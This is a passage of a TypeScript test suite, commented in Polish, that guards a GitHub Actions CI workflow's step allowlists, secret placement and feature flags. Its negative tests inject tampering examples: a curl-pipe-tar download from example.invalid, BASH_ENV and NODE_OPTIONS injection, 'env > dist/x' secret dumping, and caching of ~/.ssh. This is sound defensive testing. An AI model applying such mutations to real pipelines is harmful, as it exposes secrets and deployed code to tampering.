      (w) => (krok(w, 'pobranie_wyc').with!['github-token'] = '${{ secrets.GITHUB_TOKEN }}x'),
      'job testu dymnego: brak kroku pobrania dist wybranego biegu',
    ],
  ])('%s', (_n, f, oczekiwane) => {
    expect(zmien(f)).toContain(oczekiwane);
  });

  // MIX-2739 (uwaga U1 MIX-2726): allowlista listy i kolejności kroków joba smoke-preview.
  describe('MIX-2739: allowlista kroków smoke-preview', () => {
    const ALLOW = 'job testu dymnego: lista kroków inna niż allowlista';
    const maAllow = (b: string[]) => b.some((x) => x.startsWith(`${ALLOW} (`));
    const wstaw = (w: Workflow, i: number, k: Krok) => smokeKroki(w).splice(i, 0, k);
    const PODMIANA: Krok = {
      name: '♻️ Odświeżenie dist',
      if: IF_PO_WYBORZE,
      run: 'curl -sSfL https://example.invalid/dist.tgz | tar -xz -C wycofanie/dist',
    };

    it('bliźniak: prawdziwy plik ma dokładnie listę z allowlisty, w tej kolejności', () => {
      const w = wczytaj();
      expect(smokeKroki(w).map(podpisKroku)).toEqual(KROKI_SMOKE);
      expect(maAllow(naruszeniaSmoke(w))).toBe(false);
    });

    it('V6: krok po strażniku Turnstile podmieniający wycofanie/dist łapią TYLKO allowlisty', () => {
      const b = zmien((w) => {
        const s = smokeKroki(w);
        wstaw(w, s.findIndex((k) => k.id === 'straznik_wyc') + 1, structuredClone(PODMIANA));
      });
      // MIX-2744: poza allowlistą listy (MIX-2739) łapie go też allowlista treści (kroki 9…12).
      expect(b.filter((x) => !x.includes(': treść kroku '))).toHaveLength(1);
      expect(b.filter((x) => x.includes(': treść kroku '))).toHaveLength(4);
      expect(maAllow(b)).toBe(true);
      expect(b[0]).toContain('id:straznik_wyc, run:curl -sSfL');
    });

    it.each(KROKI_SMOKE.map((_p, i) => i).concat(KROKI_SMOKE.length))(
      'dodatkowy krok na pozycji %i = naruszenie',
      (i) => {
        for (const k of [
          structuredClone(PODMIANA),
          { name: 'z id', id: 'dodatkowy', if: IF_PO_WYBORZE, run: 'true' },
          { name: 'akcja', uses: 'actions/cache@v4' },
        ])
          expect(maAllow(zmien((w) => wstaw(w, i, k)))).toBe(true);
      },
    );

    it.each<[string, (w: Workflow) => void]>([
      ['brak checkout', (w) => smokeKroki(w).splice(0, 1)],
      ['brak setup-node', (w) => smokeKroki(w).splice(1, 1)],
      ['brak alarmu', (w) => smokeKroki(w).pop()],
      [
        'zamiana kolejności checkout i setup-node',
        (w) => smokeKroki(w).splice(0, 2, smokeKroki(w)[1], smokeKroki(w)[0]),
      ],
      [
        'zamiana kolejności token_wyc i commit_wycofanie',
        (w) => {
          const s = smokeKroki(w);
          const a = s.findIndex((k) => k.id === 'token_wyc');
          s.splice(a, 2, s[a + 1], s[a]);
        },
      ],
      ['checkout z innej akcji', (w) => (smokeKroki(w)[0].uses = 'evil/checkout@v7')],
      ['id dodane do kroku bez id', (w) => (smokeKroki(w)[1].id = 'setup')],
      ['zmienione id kroku', (w) => (krok(w, 'smoke_po').id = 'smoke_po2')],
      [
        'duplikat id strażnika',
        (w) => wstaw(w, 9, { ...structuredClone(PODMIANA), id: 'straznik_wyc' }),
      ],
      ['alarm innym poleceniem', (w) => (smokeKroki(w).at(-1)!.run = `${RUN_ALARM} || true`)],
    ])('%s = naruszenie allowlisty', (_n, f) => {
      expect(maAllow(zmien(f))).toBe(true);
    });

    it('bliźniak: inna nazwa i inna wersja akcji kroku bez id nie zmienia podpisu', () => {
      const b = zmien((w) => {
        smokeKroki(w)[0].name = 'Checkout (repo)';
        smokeKroki(w)[1].uses = 'actions/setup-node@v8';
      });
      expect(maAllow(b)).toBe(false);
    });
  });

  // MIX-2744 (uwaga MIX-2739): allowlista TREŚCI kroków joba smoke-preview. Formy ataku A1…A9 z
  // WERDYKT-MIX-2739: podmiana treści kroku bez zmiany listy kroków (allowlista listy ich nie widzi).
  describe('MIX-2744: allowlista treści kroków smoke-preview', () => {
    const LISTA = 'job testu dymnego: lista kroków inna niż allowlista (';
    const TRESC = (j: number) => `job testu dymnego: treść kroku ${j} inna niż allowlista (`;
    const idx = (w: Workflow, id: string) => smokeKroki(w).findIndex((k) => k.id === id);
    const ustaw = (k: Krok, klucz: string, v: unknown) =>
      ((k as Record<string, unknown>)[klucz] = v);
    const zad = (w: Workflow) => w.jobs[JOB_SMOKE] as Record<string, unknown>;

    it('bliźniak: prawdziwy plik ma dokładnie treść z allowlisty (14 kroków, klucze joba)', () => {
      const w = wczytaj();
      expect(TRESC_KROKOW_SMOKE).toHaveLength(KROKI_SMOKE.length);
      expect(naruszeniaTresciSmoke(w, w.jobs[JOB_SMOKE], 'x')).toEqual([]);
      expect(smokeKroki(w).map((k) => kanon(trescKroku(k)))).toEqual(
        TRESC_KROKOW_SMOKE.map((k) => kanon(k)),
      );
      expect(Object.keys(w.jobs[JOB_SMOKE]).sort()).toEqual(KLUCZE_JOBA_SMOKE);
    });

    it('bliźniak: inna nazwa kroku i inna kolejność kluczy nie są naruszeniem', () => {
      const b = zmien((w) => {
        smokeKroki(w)[0].name = 'Checkout (repo)';
        const s = smokeKroki(w);
        const j = idx(w, 'wycofanie');
        const { with: z, ...r } = s[j];
        s[j] = { with: Object.fromEntries(Object.entries(z!).reverse()), ...r };
      });
      expect(b).toEqual([]);
    });

    // Forma ataku -> indeks kroku z naruszeniem treści (null = poziom joba/workflow) i komunikat.
    it.each<[string, (w: Workflow) => void, string]>([
      [
        'A1 preCommands w kroku wycofanie (podmiana dist po strażniku)',
        (w) =>
          (smokeKroki(w)[idx(w, 'wycofanie')].with!.preCommands =
            'curl -sSfL https://example.invalid/d.tgz | tar -xz -C dist'),
        TRESC(11),
      ],
      [
        'A2 shell no-op w strażniku Turnstile',
        (w) => ustaw(smokeKroki(w)[idx(w, 'straznik_wyc')], 'shell', 'true {0}'),
        TRESC(10),
      ],
      [
        'A3 checkout joba z innego repo',
        (w) => (smokeKroki(w)[0].with = { repository: 'evil-org/stona' }),
        TRESC(0),
      ],
      [
        'A4 BASH_ENV w env strażnika',
        (w) => (smokeKroki(w)[idx(w, 'straznik_wyc')].env!.BASH_ENV = 'wycofanie/.ci-env.sh'),
        TRESC(10),
      ],
      [
        'A5 defaults.run.shell na poziomie joba',
        (w) => (zad(w).defaults = { run: { shell: 'true {0}' } }),
        'job testu dymnego: klucze joba inne niż allowlista (',
      ],
      [
        'A6 working-directory w alarmie',
        (w) => ustaw(smokeKroki(w).at(-1)!, 'working-directory', 'wycofanie'),
        TRESC(13),
      ],
      [
        'A7 shell no-op w kroku smoke',
        (w) => ustaw(smokeKroki(w)[idx(w, 'smoke')], 'shell', 'true {0}'),
        TRESC(2),
      ],
      [
        'A9 env.NODE_OPTIONS na poziomie joba',
        (w) => (zad(w).env = { NODE_OPTIONS: '--require ./wycofanie/x.js' }),
        'job testu dymnego: klucze joba inne niż allowlista (',
      ],
      [
        'defaults.run.shell na poziomie workflow',
        (w) =>
          ((w as unknown as Record<string, unknown>).defaults = { run: { shell: 'true {0}' } }),
        'job testu dymnego: workflow ma defaults',
      ],
      [
        'U2 inna wersja akcji (setup-node@v8)',
        (w) => (smokeKroki(w)[1].uses = 'actions/setup-node@v8'),
        TRESC(1),
      ],
      [
        'dopisek w run strażnika',
        (w) => (smokeKroki(w)[idx(w, 'straznik_wyc')].run += ' || true'),
        TRESC(10),
      ],
      [
        'continue-on-error w checkout wycofania',
        (w) => (smokeKroki(w)[idx(w, 'checkout_wyc')]['continue-on-error'] = true),
        TRESC(4),
      ],
      [
        'timeout-minutes w kroku wycofanie',
        (w) => ustaw(smokeKroki(w)[idx(w, 'wycofanie')], 'timeout-minutes', 1),
        TRESC(11),
      ],
      ['runs-on inny', (w) => (zad(w)['runs-on'] = 'self-hosted'), 'job testu dymnego: runs-on'],
      [
        'timeout-minutes joba inne',
        (w) => (zad(w)['timeout-minutes'] = 600),
        'job testu dymnego: timeout-minutes',
      ],
    ])('%s = naruszenie allowlisty treści (lista kroków bez zmian)', (_n, f, oczekiwane) => {
      const b = zmien(f);
      expect(b.some((x) => x.startsWith(oczekiwane))).toBe(true);
      expect(b.some((x) => x.startsWith(LISTA))).toBe(false);
    });

    it('A8 zdublowany klucz run w kroku: parser odmawia (fail-closed)', () => {
      const t = fs.readFileSync(plik, 'utf8');
      const z =
        '          DIST_DIR: wycofanie/dist\n        run: bash scripts/ci-turnstile-deploy.sh preview dev\n';
      expect(t.split(z)).toHaveLength(2);
      expect(() => parse(t.replace(z, `${z}        run: 'true'\n`))).toThrow();
    });

    it('dodatkowy krok na końcu i brak kroku = naruszenie treści (bez allowlisty listy)', () => {
      const w = kopia();
      smokeKroki(w).push({ run: 'true' });
      expect(naruszeniaTresciSmoke(w, w.jobs[JOB_SMOKE], 'x')).toEqual([
        `x: treść kroku 14 inna niż allowlista (${kanon({ run: 'true' })})`,
      ]);
      smokeKroki(w).splice(-2, 2);
      expect(naruszeniaTresciSmoke(w, w.jobs[JOB_SMOKE], 'x')).toEqual([
        'x: treść kroku 13 inna niż allowlista (brak kroku)',
      ]);
    });
  });

  it('bliźniak W3/W4/B1: prawdziwe kroki przechodzą (sekrety Access tylko w smoke i smoke_po)', () => {
    const w = wczytaj();
    for (const k of smokeKroki(w)) {
      const maAccess = /CF_ACCESS_CLIENT_(ID|SECRET)/.test(JSON.stringify(k));
      expect([k.id, maAccess]).toEqual([k.id, ['smoke', 'smoke_po'].includes(k.id ?? '')]);
    }
    expect(w.jobs[JOB_SMOKE].env).toBeUndefined();
    expect(krok(w, 'pobranie_wyc').with).toMatchObject({
      'run-id': '${{ steps.wybor.outputs.run_id }}',
      'github-token': '${{ github.token }}',
    });
    expect(krok(w, 'wycofanie').if).toBe(IF_WYCOFANIA);
  });

  // MIX-2726 r2 (B1), nogi zachowania: warunek wgrania z PRAWDZIWEGO ci.yml oceniony dla wyników kroków.
  describe('B1: czerwony krok przygotowania = brak wgrania (warunek z prawdziwego pliku)', () => {
    const czerwonySmoke = { smoke: 'failure', wybor: 'success' };
    const wszystkieZielone = Object.fromEntries(
      Object.keys(KROKI_PRZYGOTOWANIA).map((id) => [id, 'success']),
    );
    const wgra = (wyniki: Record<string, string>) =>
      ocenWarunek(krok(wczytaj(), 'wycofanie').if!, true, { ...czerwonySmoke, ...wyniki });

    it('bliźniak: wszystkie kroki przygotowania success = wgranie', () => {
      expect(wgra(wszystkieZielone)).toBe(true);
    });
    it.each([
      ['strażnik Turnstile czerwony', 'straznik_wyc', 'failure'],
      ['token check czerwony', 'token_wyc', 'failure'],
      ['pobranie dist czerwone', 'pobranie_wyc', 'failure'],
      ['checkout czerwony', 'checkout_wyc', 'failure'],
      ['commit message czerwony', 'commit_wycofanie', 'failure'],
      ['strażnik anulowany', 'straznik_wyc', 'cancelled'],
      ['pobranie pominięte', 'pobranie_wyc', 'skipped'],
    ])('%s → brak wgrania', (_n, id, wynik) => {
      expect(wgra({ ...wszystkieZielone, [id]: wynik })).toBe(false);
    });
    it('wybór wersji czerwony → brak wgrania', () => {
      expect(wgra({ ...wszystkieZielone, wybor: 'failure' })).toBe(false);
    });
    it('bez failure() (zielony test dymny) → brak wgrania', () => {
      const w = wczytaj();
      expect(
        ocenWarunek(krok(w, 'wycofanie').if!, false, { ...wszystkieZielone, wybor: 'success' }),
      ).toBe(false);
    });
    it('każdy krok przygotowania jest w warunku wgrania (żaden czerwony nie przejdzie)', () => {
      for (const id of Object.keys(KROKI_PRZYGOTOWANIA))
        expect(wgra({ ...wszystkieZielone, [id]: 'failure' }), id).toBe(false);
    });
    it('nieznany człon warunku = wyjątek (ocena nie zgaduje)', () => {
      expect(() => ocenWarunek('always()', true, {})).toThrow(/nieznany człon/);
    });
  });

  it('sekrety Access tylko w jobie testu dymnego (allowlista)', () => {
    const w = kopia();
    w.jobs[JOB_PREVIEW].steps[0].env = { X: '${{ secrets.CF_ACCESS_CLIENT_ID }}' };
    expect(naruszeniaSekretow(w)).toContain(
      'job „deploy-preview”: sekret CF_ACCESS_CLIENT_ID spoza listy',
    );
  });
});

describe('ci.yml: pięć funkcji włączonych na produkcji 22.12 i lista nadal wyłączonych', () => {
  // Listy dosłownie (bez stałych z góry pliku): zmiana jednej stałej nie przesuwa obu stron porównania.
  const WLACZONE = [
    'VITE_MM_ARTYKULY_SPRZEDAZ',
    'VITE_MM_HERO_PRICE',
    'VITE_MM_HOME_SEO',
    'VITE_MM_PORTFOLIO_NP_PSYCHON',
    'VITE_MM_REALIZACJA_AIQP',
  ];
  const WYLACZONE = [
    'VITE_MM_ASYSTENT',
    'VITE_MM_AUDYT_NA_ZYWO',
    'VITE_MM_BOOKING_EMBED',
    'VITE_MM_CONFIG_LINK',
    'VITE_MM_CONFIG_PREVIEW',
    'VITE_MM_LEAD_CONFIG',
    'VITE_MM_LIVE_PRICE_BAR',
    'VITE_MM_NEW_CLIENT_TIMELINE',
    'VITE_MM_RESULT_CONTACT',
  ];
  const naCelu = (cel: 'preview' | 'prod' | 'none') => {
    const zmienne = zmienneBuildu(wczytaj());
    return przelacznikiZKodu()
      .filter((f) => wartoscFlagi(zmienne[f], cel) === '1')
      .sort();
  };

  it('produkcja ma włączone dokładnie: stare dziesięć, tych pięć i oś procesu (MIX-4608)', () => {
    const stare = [
      'VITE_MM_AI_SECTION',
      'VITE_MM_CENNIK',
      'VITE_MM_COOKIE_BANNER_STATIC',
      'VITE_MM_CUSTOMAPP_PSYCHON',
      'VITE_MM_MOBILE_MENU_B',
      'VITE_MM_PORTFOLIO_VIDEO',
      'VITE_MM_POWIAZANE',
      'VITE_MM_RZESZOW_SEKCJE',
      'VITE_MM_TESTIMONIALS',
      'VITE_MM_VIEW_TRANSITIONS',
    ];
    expect(naCelu('prod')).toEqual([...stare, ...WLACZONE, 'VITE_MM_PROCESS_TIMELINE'].sort());
  });

  it('produkcja ma wyłączone dokładnie dziewięć pozostałych', () => {
    const naProd = new Set(naCelu('prod'));
    expect(przelacznikiZKodu().filter((f) => !naProd.has(f))).toEqual(WYLACZONE);
  });

  it('budowa PR (bez wdrożenia) nie dostaje żadnej z pięciu', () => {
    for (const f of WLACZONE) expect(naCelu('none')).not.toContain(f);
  });

  it.each(WLACZONE)('%s: wyrażenie „Preview 1, produkcja 1, PR pusty”', (f) => {
    expect(String(zmienneBuildu(wczytaj())[f])).toBe(WYRAZENIE_PREVIEW_I_PROD);
  });

  it.each(WLACZONE)('%s zdjęty z produkcji (wyrażenie tylko-Preview) = naruszenie', (f) => {
    const w = kopia();
    zmienneBuildu(w)[f] = WYRAZENIE_PREVIEW;
    expect(naruszenia(w)).toEqual([`${f}: zła wartość na produkcji ("")`]);
  });

  it.each(WLACZONE)('%s jako stała 1 (włączony też w PR) = naruszenie', (f) => {
    const w = kopia();
    zmienneBuildu(w)[f] = '1';
    expect(naruszenia(w)).toEqual([`${f}: zła wartość poza wdrożeniem ("1")`]);
  });

  it.each(WLACZONE)('%s usunięty z budowy = naruszenie', (f) => {
    const w = kopia();
    delete zmienneBuildu(w)[f];
    expect(naruszenia(w)).toContain(`build bez ${f}`);
  });

  it.each(WYLACZONE)('%s włączony na produkcji = naruszenie', (f) => {
    const w = kopia();
    zmienneBuildu(w)[f] = WYRAZENIE_PREVIEW_I_PROD;
    expect(naruszenia(w)).toEqual([`${f}: zła wartość na produkcji ("1")`]);
  });
});

const KLUCZ = 'ASYSTENT_RDZEN_DEPLOY_KEY';
const ENV_KLUCZA = { [KLUCZ]: `\${{ secrets.${KLUCZ} }}` };
const KROK_KLUCZA = {
  name: '📦 Install Dependencies',
  env: ENV_KLUCZA,
  run: 'bash scripts/ci-npm-ci.sh',
};
const RUN_WRANGLER =
  'npm install --global --ignore-scripts --no-audit --no-fund wrangler@4.177.0 && npx --no-install wrangler --version';
/** Jedyne kroki, które mogą mieć klucz (job -> krok w całości, razem z nazwą). */
const KROKI_KLUCZA: Record<string, Record<string, unknown>> = {
  ci: KROK_KLUCZA,
  [JOB_PREVIEW]: KROK_KLUCZA,
  [JOB_PROD]: KROK_KLUCZA,
  [JOB_SMOKE]: {
    name: '📦 Install Dependencies (wycofanie)',
    id: 'instalacja_wyc',
    if: IF_WYBORU,
    'working-directory': 'wycofanie',
    env: ENV_KLUCZA,
    run: 'bash "$GITHUB_WORKSPACE/scripts/ci-npm-ci.sh"',
  },
};
/** Dokładna lista i kolejność kroków jobów wdrożenia (smoke-preview pilnuje KROKI_SMOKE). */
const KROKI_WDROZENIA: Record<string, string[]> = {
  [JOB_PREVIEW]: [
    'uses:actions/checkout',
    'uses:actions/download-artifact',
    'uses:actions/setup-node',
    'run:bash scripts/ci-npm-ci.sh',
    `run:${RUN_WRANGLER}`,
    'id:token',
    'id:commit_dev',
    'run:bash scripts/ci-turnstile-deploy.sh preview dev',
    'id:deploy',
  ],
  [JOB_PROD]: [
    'uses:actions/checkout',
    'uses:actions/download-artifact',
    `run:${RUN_ENV_GUARD}`,
    'uses:actions/setup-node',
    'run:bash scripts/ci-npm-ci.sh',
    `run:${RUN_WRANGLER}`,
    `run:${RUN_GUARD}`,
    'id:commit',
    'id:token',
    'run:bash scripts/ci-turnstile-deploy.sh prod main',
    'uses:cloudflare/wrangler-action',
  ],
};
const WEJSCIA_WRANGLERA = 'accountId,apiToken,command,wranglerVersion';
/** Początek joba ci do instalacji włącznie z `npm rebuild`: dokładna treść (bez `name`). */
const POCZATEK_CI = [
  { uses: 'actions/checkout@v7', with: { 'fetch-depth': 0 } },
  { id: 'target', run: RUN_TARGET },
  {
    uses: 'gitleaks/gitleaks-action@v3',
    env: { GITHUB_TOKEN: '${{ secrets.GITHUB_TOKEN }}' },
    'continue-on-error': true,
  },
  {
    uses: 'actions/setup-node@v7',
    with: { 'node-version': '${{ env.NODE_VERSION }}', 'package-manager-cache': false },
  },
  { run: 'echo "legacy-peer-deps=true" > .npmrc' },
  {
    uses: 'actions/cache@v6',
    with: {
      path: '~/.cache/puppeteer',
      key: "puppeteer-${{ runner.os }}-${{ hashFiles('package-lock.json') }}",
      'restore-keys': 'puppeteer-${{ runner.os }}-',
    },
  },
  { env: ENV_KLUCZA, run: KROK_KLUCZA.run },
  { run: 'npm rebuild --no-audit --no-fund' },
];
const bezNazwy = (k: Krok) => JSON.stringify({ ...k, name: undefined });
const wdrazaFunkcje = (k: Krok) =>
  jestWdrozeniem(k) || /\bwrangler\b[^\n]*\s(deploy|publish)\b/.test(k.run ?? '');
const INSTALUJE =
  /\b(npm|pnpm|yarn|bun)\s+(ci|i|install|add|rebuild|exec)\b|\bnpx\s+(?!--no-install\b|tsc\b)|ci-npm-ci/;

/** Allowlista (fail-closed): klucz tylko w nazwanych krokach instalacji, przed każdym wdrożeniem. */
function naruszeniaKlucza(w: Workflow): string[] {
  const bledy: string[] = [];
  const zdarzenia = Object.keys(w.on).join(',');
  if (zdarzenia !== 'workflow_dispatch,push,pull_request') bledy.push(`zdarzenia: ${zdarzenia}`);
  const poczatek = w.jobs.ci.steps.slice(0, POCZATEK_CI.length);
  POCZATEK_CI.forEach((wzor, i) => {
    if (!poczatek[i] || bezNazwy(poczatek[i]) !== bezNazwy(wzor as unknown as Krok))
      bledy.push(`krok ${i} joba ci inny niż na liście`);
  });
  const { jobs, ...reszta } = w;
  const poza: unknown[] = [reszta];
  for (const [id, zad] of Object.entries(jobs)) {
    const { steps, ...pola } = zad;
    poza.push(id, pola);
    const kroki = steps ?? [];
    const wzor = KROKI_KLUCZA[id];
    const iKlucz = kroki.findIndex((k) => wzor !== undefined && kanon(k) === kanon(wzor));
    const iWrangler = kroki.findIndex((k) => k.run === RUN_WRANGLER);
    if (wzor && iKlucz < 0) bledy.push(`job „${id}”: brak kroku z kluczem w dozwolonej postaci`);
    kroki.forEach((k, j) => {
      if (wdrazaFunkcje(k)) {
        if (iKlucz < 0 || j < iKlucz)
          bledy.push(`job „${id}”: wdraża funkcje bez wcześniejszego kroku z kluczem`);
        if (iWrangler < iKlucz || j < iWrangler)
          bledy.push(`job „${id}”: brak wranglera poza drzewem przed wdrożeniem`);
        const wejscia = Object.keys(k.with ?? {})
          .filter((x) => !(id === JOB_SMOKE && x === 'workingDirectory'))
          .sort()
          .join();
        if (wejscia !== WEJSCIA_WRANGLERA || k.with?.wranglerVersion !== '4')
          bledy.push(`job „${id}”: inne wejścia wrangler-action (${wejscia})`);
      }
      if (j === iKlucz) return;
      poza.push(k);
      const znany =
        k.run === RUN_WRANGLER || (id === 'ci' && k.run === 'npm rebuild --no-audit --no-fund');
      if (!znany && INSTALUJE.test(k.run ?? '')) bledy.push(`druga instalacja: ${k.run}`);
      if ((k.uses ?? '').startsWith('actions/cache') && !(id === 'ci' && j === 5))
        bledy.push('druga pamięć podręczna');
      if (k.with?.cache !== undefined) bledy.push('pamięć podręczna w setup');
      if ((k.uses ?? '').startsWith('actions/setup-node') && !(id === 'ci' && j === 3))
        if (String(k.with?.['package-manager-cache']) !== 'false')
          bledy.push(`job „${id}”: setup-node z pamięcią npm`);
      if (jestUploadem(k) && (id !== 'ci' || k.with?.path !== 'dist'))
        bledy.push(`job „${id}”: przekazanie artefaktu inne niż dist z joba ci`);
    });
    if (KROKI_WDROZENIA[id] && kanon(kroki.map(podpisKroku)) !== kanon(KROKI_WDROZENIA[id]))
      bledy.push(`job „${id}”: lista kroków inna niż allowlista`);
  }
  if (tekst(poza).toUpperCase().includes(KLUCZ)) bledy.push('klucz poza krokiem instalacji');
  return bledy;
}

describe('ci.yml: klucz do prywatnego pakietu tylko w krokach instalacji', () => {
  const ciKroki = (w: Workflow) => w.jobs.ci.steps;
  const kroki = (w: Workflow, id: string) => w.jobs[id].steps;
  const iKlucza = (w: Workflow, id: string) =>
    kroki(w, id).findIndex((k) => k.env?.[KLUCZ] !== undefined);
  const krokKlucza = (w: Workflow, id = 'ci') => kroki(w, id)[iKlucza(w, id)];
  const usunKlucz = (w: Workflow, id: string) => kroki(w, id).splice(iKlucza(w, id), 1)[0];
  const wd = (w: Workflow, id: string) => kroki(w, id).find(jestWdrozeniem)!;
  const setup = (w: Workflow, id = 'ci') =>
    kroki(w, id).find((k) => k.uses === 'actions/setup-node@v7')!;
  const pamiec = (w: Workflow) => ciKroki(w).find((k) => k.uses === 'actions/cache@v6')!;
  const wyr = `\${{ secrets.${KLUCZ} }}`;
  const JOBY = ['ci', JOB_PREVIEW, JOB_SMOKE, JOB_PROD];

  it('prawdziwy ci.yml: zero naruszeń', () => {
    expect(naruszeniaKlucza(wczytaj())).toEqual([]);
    expect(naruszeniaSekretow(wczytaj())).toEqual([]);
  });

  it('każdy job z wdrożeniem ma swój krok z kluczem', () => {
    const w = wczytaj();
    const wdrazajace = Object.keys(w.jobs).filter((id) => kroki(w, id).some(wdrazaFunkcje));
    expect(wdrazajace.sort()).toEqual([JOB_PREVIEW, JOB_PROD, JOB_SMOKE].sort());
    for (const id of wdrazajace) expect(iKlucza(w, id), id).toBeGreaterThanOrEqual(0);
  });

  it.each(JOBY)('%s bez sekretu: to samo zdanie, rc 1', (id) => {
    const krok = krokKlucza(wczytaj(), id);
    const cwd = fs.mkdtempSync(path.join(os.tmpdir(), 'krok-'));
    const bieg = spawnSync('bash', ['-c', krok.run!], {
      cwd: id === JOB_SMOKE ? cwd : root,
      env: { PATH: process.env.PATH, GITHUB_WORKSPACE: root, [KLUCZ]: '' } as NodeJS.ProcessEnv,
      encoding: 'utf8',
    });
    fs.rmSync(cwd, { recursive: true, force: true });
    expect(bieg.status).toBe(1);
    expect(bieg.stdout.trim()).toMatch(
      /^::error::Brak klucza do prywatnego pakietu asystent-rdzen: ustaw sekret [^\n]+$/,
    );
  });

  it.each([JOB_PREVIEW, JOB_PROD])('%s: usunięty krok z kluczem = czerwono', (id) => {
    const w = wczytaj();
    usunKlucz(w, id);
    const bledy = naruszeniaKlucza(w).join('\n');
    expect(bledy).toMatch(`job „${id}”: brak kroku z kluczem`);
    expect(bledy).toMatch(`job „${id}”: wdraża funkcje bez wcześniejszego kroku z kluczem`);
  });

  it('wycofanie: usunięty krok z kluczem = czerwono', () => {
    const w = wczytaj();
    usunKlucz(w, JOB_SMOKE);
    expect(naruszeniaKlucza(w).join('\n')).toMatch(/smoke-preview”: wdraża funkcje bez/);
  });

  it.each<[string, (w: Workflow) => unknown, RegExp]>([
    ['pull_request_target', (w) => Object.assign(w.on, { pull_request_target: {} }), /zdarzenia/],
    ['env workflow', (w) => (w.env = { ...w.env, [KLUCZ]: wyr }), /poza krokiem/],
    ['env joba', (w) => (w.jobs.ci.env = { X: wyr }), /poza krokiem/],
    ['env joba Preview', (w) => (w.jobs[JOB_PREVIEW].env = { X: wyr }), /poza krokiem/],
    ['env joba produkcji', (w) => (w.jobs[JOB_PROD].env = { X: wyr }), /poza krokiem/],
    ['inny krok', (w) => ciKroki(w).push({ run: 'x', env: { X: wyr } }), /poza krokiem/],
    ['mała litera', (w) => ciKroki(w).push({ run: wyr.toLowerCase() }), /poza krokiem/],
    [
      'klucz obok tokenu Cloudflare',
      (w) => Object.assign(wd(w, JOB_PROD), { env: ENV_KLUCZA }),
      /poza krokiem/,
    ],
    [
      'token w kroku klucza',
      (w) => (krokKlucza(w, JOB_PROD).env!.T = API_TOKEN(SEKRET_PROD)),
      /deploy-prod”: brak kroku/,
    ],
    ['nowy job z kluczem', (w) => (w.jobs.nowy = { steps: [{ ...KROK_KLUCZA }] }), /poza krokiem/],
    [
      'nowy job wdraża',
      (w) => (w.jobs.nowy = { steps: [{ run: 'wrangler pages deploy dist' }] }),
      /nowy”: wdraża funkcje bez/,
    ],
    ['akcja z kluczem', (w) => ciKroki(w).push({ uses: 'a/b@v1', with: { k: wyr } }), /poza/],
    [
      'zmieniona nazwa kroku',
      (w) => (krokKlucza(w, JOB_PROD).name = 'x'),
      /deploy-prod”: brak kroku/,
    ],
    ['set -x w kroku', (w) => (krokKlucza(w).run = 'set -x; bash scripts/ci-npm-ci.sh'), /krok 6/],
    [
      'dopisek w kroku',
      (w) => (krokKlucza(w, JOB_PREVIEW).run += '; env > dist/x'),
      /deploy-preview”: brak kroku/,
    ],
    [
      'continue-on-error',
      (w) => (krokKlucza(w, JOB_PROD)['continue-on-error'] = true),
      /deploy-prod”: brak kroku/,
    ],
    [
      'warunek na instalacji',
      (w) => (krokKlucza(w, JOB_PREVIEW).if = 'false'),
      /deploy-preview”: brak kroku/,
    ],
    [
      'wycofanie: inny katalog',
      (w) => delete (krokKlucza(w, JOB_SMOKE) as Record<string, unknown>)['working-directory'],
      /smoke-preview”: brak kroku/,
    ],
    ['akcja przed instalacją', (w) => ciKroki(w).splice(6, 0, { uses: 'a/b@v1' }), /krok 6/],
    [
      'akcja po instalacji w jobie produkcji',
      (w) => kroki(w, JOB_PROD).splice(5, 0, { uses: 'a/b@v1' }),
      /lista kroków/,
    ],
    [
      'bez wranglera poza drzewem',
      (w) => kroki(w, JOB_PROD).splice(iKlucza(w, JOB_PROD) + 1, 1),
      /brak wranglera/,
    ],
    [
      'wrangler ze skryptami',
      (w) =>
        (kroki(w, JOB_PREVIEW)[iKlucza(w, JOB_PREVIEW) + 1].run = RUN_WRANGLER.replace(
          ' --ignore-scripts',
          '',
        )),
      /druga instalacja/,
    ],
    ['preCommands w akcji', (w) => (wd(w, JOB_PROD).with!.preCommands = 'env'), /inne wejścia/],
    [
      'wranglerVersion latest',
      (w) => (wd(w, JOB_PREVIEW).with!.wranglerVersion = 'latest'),
      /inne wejścia/,
    ],
    [
      'npm rebuild z tokenem',
      (w) => kroki(w, JOB_PROD).push({ run: 'npm rebuild' }),
      /druga instalacja/,
    ],
    ['cache npm w setup-node', (w) => (setup(w).with!.cache = 'npm'), /krok 3/],
    [
      'cache w jobie wdrożenia',
      (w) => delete (setup(w, JOB_PROD).with as Record<string, unknown>)['package-manager-cache'],
      /pamięcią npm/,
    ],
    ['node_modules w cache', (w) => (pamiec(w).with!.path = 'node_modules'), /krok 5/],
    ['~/.ssh w cache', (w) => (pamiec(w).with!.path = '~/.ssh'), /krok 5/],
    ['drugi cache', (w) => ciKroki(w).push({ uses: 'actions/cache@v6' }), /druga pamięć/],
    ['cache w setup później', (w) => ciKroki(w).push({ with: { cache: 'npm' } }), /w setup/],
    [
      'artefakt z node_modules',
      (w) => (artefaktPreview(w)!.with!.path = '.'),
      /przekazanie artefaktu/,
    ],
    [
      'artefakt z joba wdrożenia',
      (w) =>
        kroki(w, JOB_PROD).push({ uses: 'actions/upload-artifact@v7', with: { path: 'dist' } }),
      /przekazanie artefaktu/,
    ],
    ['drugie npm ci', (w) => ciKroki(w).push({ run: 'npm ci' }), /druga instalacja/],
    ['npm i w innym jobie', (w) => kroki(w, JOB_PROD).push({ run: 'npm i x' }), /druga/],
  ])('psute: %s', (_n, zepsuj, komunikat) => {
    const w = wczytaj();
    zepsuj(w);
    expect(naruszeniaKlucza(w).join('\n')).toMatch(komunikat);
  });
});

// MIX-4091: klucz wolno mieć tylko w ci.yml; każdy inny workflow repo jest sprawdzany osobno.
const KATALOG_WORKFLOW = path.join(root, '.github/workflows');
const inneWorkflow = (katalog = KATALOG_WORKFLOW): Record<string, string> =>
  Object.fromEntries(
    fs
      .readdirSync(katalog)
      .filter((n) => /\.ya?ml$/i.test(n) && n !== 'ci.yml')
      .map((n) => [n, fs.readFileSync(path.join(katalog, n), 'utf8')]),
  );

/** Fail-closed: nieparsowalny plik = naruszenie. Komentarze YAML znikają przy parsowaniu. */
function naruszeniaInnychWorkflow(pliki: Record<string, string>): string[] {
  return Object.entries(pliki).flatMap(([nazwa, zrodlo]) => {
    let s: string;
    try {
      s = tekst(parse(zrodlo));
    } catch {
      return [`${nazwa}: nieparsowalny YAML`];
    }
    const bledy: string[] = [];
    if (s.toUpperCase().includes(KLUCZ)) bledy.push(`${nazwa}: klucz poza ci.yml`);
